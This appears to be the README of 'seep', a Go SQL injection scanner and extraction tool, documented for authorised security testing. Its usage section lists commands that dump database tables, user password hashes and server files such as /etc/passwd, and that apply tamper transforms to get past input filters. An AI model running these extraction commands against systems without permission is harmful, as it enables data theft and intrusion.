# seep

A fast, dependency-free SQL injection scanner and data-extraction engine. seep tests
every query and body parameter with four complementary techniques — error-based,
boolean-based blind, time-based blind and union-based — across multiple quote contexts,
confirms each finding before reporting it, and then reads the database out through the
same injection point.

## Features

- **Error-based** detection with marker-carrying extraction payloads (extractvalue,
  updatexml, cast and convert) confirmed by the echoed marker, backed by error-message
  signatures for MySQL/MariaDB, PostgreSQL, Microsoft SQL Server, Oracle, SQLite and IBM
  Db2 drawn from each engine's own diagnostics.
- **Boolean-based blind** detection that calibrates against a two-request baseline noise
  floor, normalises out the echoed injection value, adds OR-based payloads and confirms
  over two independent rounds, so it survives dynamic pages and reflected input.
- **Time-based blind** detection that injects an engine-specific delay and requires the
  slow response to reproduce, suppressing network-jitter false positives.
- **Union-based** detection that counts columns with order-by probing and confirms a
  reflected marker.
- **Data extraction** through union, error-based, boolean-blind and time-blind channels,
  with engine-aware SQL for MySQL/MariaDB, PostgreSQL, Microsoft SQL Server, Oracle and
  SQLite: banner, databases, tables, columns and row dumps.
- Query-string and `application/x-www-form-urlencoded` body parameters, across numeric,
  single-quote, double-quote and parenthesis contexts.
- Selectable techniques, repeatable headers, cookies, method override, proxy, insecure
  TLS, concurrency and per-worker delay.
- Human-readable and JSON output.
- A single static binary with no third-party dependencies.

## Install

```bash
go install github.com/fecailabs/seep@latest
```

Or build from source:

```bash
git clone https://github.com/fecailabs/seep
cd seep
go build -o seep .
```

## Usage

```bash
seep "https://target.example/item?id=1&cat=books"
```

Read targets from standard input:

```bash
cat urls.txt | seep
```

Test body parameters:

```bash
seep -d "user=admin&id=1" "https://target.example/login"
```

Select techniques and emit JSON:

```bash
seep -technique bt -json "https://target.example/item?id=1"
```

## Data extraction

When any extraction flag is present, seep first locates an injectable parameter, then
reads the database out through it. The channel is chosen automatically — union first,
then error-based, then boolean-blind, then time-blind — or forced with `-channel`.

```bash
seep -banner "https://target.example/item?id=1"
seep -dbs "https://target.example/item?id=1"
seep -tables -D shop "https://target.example/item?id=1"
seep -columns -D shop -T users "https://target.example/item?id=1"
seep -dump -D shop -T users -C username,password -limit 50 "https://target.example/item?id=1"
seep -dump -D shop -T users -channel boolean "https://target.example/item?id=1"
seep -is-dba -users -passwords "https://target.example/item?id=1"
seep -sql-query "current_user" "https://target.example/item?id=1"
seep -file-read /etc/passwd "https://target.example/item?id=1"
seep -dump-all -D shop -csv -o shop.csv "https://target.example/item?id=1"
seep -banner -tamper space2comment,randomcase "https://target.example/item?id=1"
```

Payloads can be rewritten with `-tamper` to pass naive input filters while staying
semantically identical: `space2comment` (spaces to `/**/`), `randomcase`, `equaltolike`
(`=` to `LIKE`) and `versioned` (MySQL `/*! */`), applied in the order given to every
request, detection and extraction alike. System databases and schemas are filtered from
enumeration unless `-system` is passed.

The engine (MySQL/MariaDB, PostgreSQL, Microsoft SQL Server, Oracle or SQLite) is
fingerprinted from the target. Union pulls whole strings in band; error-based leaks them
through cast and `extractvalue` errors; the blind channels recover length and each
character by binary search, resolving character positions concurrently. `-D` scopes the
database (the schema on PostgreSQL, the owner on Oracle); without it seep uses the
current one.

### Extraction flags

| Flag | Description |
| --- | --- |
| `-banner` | Extract version, current database, current user and host |
| `-current-db` / `-current-user` | Extract just the current database / user |
| `-dbs` | Enumerate database names |
| `-tables` | Enumerate tables (scope with `-D`) |
| `-columns` | Enumerate columns (needs `-D` and `-T`) |
| `-dump` | Dump rows (needs `-T`, optional `-C`, bounded by `-start`/`-limit`) |
| `-dump-all` | Dump every non-system table of the database |
| `-users` / `-passwords` | Enumerate database accounts / password hashes |
| `-is-dba` | Report whether the current user is an administrator |
| `-sql-query` | Extract the scalar result of one SQL expression |
| `-file-read` | Read a server-side file through the injection |
| `-D` / `-T` / `-C` | Database, table, comma-separated columns |
| `-start` / `-limit` | First row offset / maximum rows to dump (0 means all) |
| `-channel` | Force a channel: `union`, `error`, `boolean` or `time` |
| `-tamper` | Payload transforms: `space2comment`, `randomcase`, `equaltolike`, `versioned` |
| `-system` | Include system databases and schemas in enumeration |
| `-csv` | Render dumps as CSV |

### Options

| Flag | Description |
| --- | --- |
| `-d` | Request body; enables POST parameter testing |
| `-X` | HTTP method override |
| `-H` | Custom header, repeatable |
| `-b` | Cookie header |
| `-p` | Comma-separated parameters to test (default: all) |
| `-technique` | Techniques to use: `b` boolean, `e` error, `t` time, `u` union (default `bet`) |
| `-dt` | Seconds of injected delay for time-based tests (default 5) |
| `-c` | Concurrent requests (default 20) |
| `-t` | Per-request timeout in seconds (default 15) |
| `-delay` | Milliseconds between requests per worker |
| `-k` | Skip TLS certificate verification |
| `-proxy` | HTTP or SOCKS proxy URL |
| `-a` | User-Agent |
| `-json` | Write results as JSON |
| `-o` | Write output to a file |
| `-nc` | Disable coloured output |
| `-q` | Suppress the banner |
| `-version` | Print the version and exit |

## Techniques

seep tests each parameter with the selected techniques in order and stops at the first
confirmed result for that parameter. Error-based and boolean-based tests are cheap;
time-based tests are gated behind an adaptive timeout and a reproduced-delay check;
union-based tests run only when requested.

## Scope

seep is for authorised security testing and research. Only test applications you own or
are explicitly permitted to assess.

## License

MIT, see [LICENSE](LICENSE).
